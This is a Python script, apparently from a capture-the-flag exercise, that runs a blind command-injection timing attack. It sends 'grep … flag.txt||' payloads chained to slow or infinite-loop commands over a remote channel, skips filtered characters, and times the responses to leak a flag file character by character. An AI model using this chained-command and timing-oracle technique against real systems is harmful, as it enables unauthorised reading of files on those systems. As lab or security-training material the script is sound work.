#!/usr/bin/env python3
import time

import solve_level4_timing_oracle as o

for branch in ["python3 -m venv xx", "python3 -m turtle", "python3 -m timeit", "perl -e for\\(\\;\\;\\)\\{\\}", "perl -e while\\(1\\)\\{\\}"]:
    for pat in ["FLAG-[A-Z0-9]", "ZZZ"]:
        payload = f"grep -i ^{pat} flag.txt||{branch}"
        if any(ch in payload for ch in "bdksc'/<>&$"):
            print("skip", branch)
            break
        client, chan = o.connect()
        t0 = time.time()
        chan.send(payload + "\n")
        text = ""
        done = False
        end = time.time() + 8
        while time.time() < end:
            while chan.recv_ready():
                text += chan.recv(8192).decode("utf-8", "replace")
                if payload in text and "Command executed" in text.split(payload, 1)[-1]:
                    done = True
                    end = 0
                    break
            time.sleep(0.03)
        print(branch, pat, "dt", round(time.time() - t0, 2), "done", done)
        chan.close()
        client.close()
